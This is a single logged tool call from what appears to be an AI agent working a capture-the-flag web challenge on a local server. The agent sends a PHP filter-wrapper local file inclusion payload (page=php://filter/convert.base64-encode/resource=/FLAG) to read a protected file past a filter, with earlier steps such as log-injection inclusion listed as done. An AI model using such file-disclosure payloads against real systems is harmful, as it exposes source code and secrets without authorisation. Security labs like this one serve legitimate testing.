# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试 page 参数直接包含 PHP 伪协议绕过防护

## Params

```json
{"@action":"directly_call_tool","directly_call_identifier":"probe_index_php_page_wrapper_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"page=php://filter/convert.base64-encode/resource=/FLAG","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32867/index.php"},"human_readable_thought":"测试 page 参数直接包含 PHP 伪协议绕过防护","next_movements":[{"id":"probe_index_params","op":"done"},{"id":"probe_posts_direct_access","op":"done"},{"id":"probe_other_dirs","op":"done"},{"id":"enum_hidden_files","op":"done"},{"id":"log_injection_include","op":"done"},{"content":"测试 /index.php?page=php://filter 绕过策略","id":"try_page_wrapper_bypass","op":"add"}]}
```

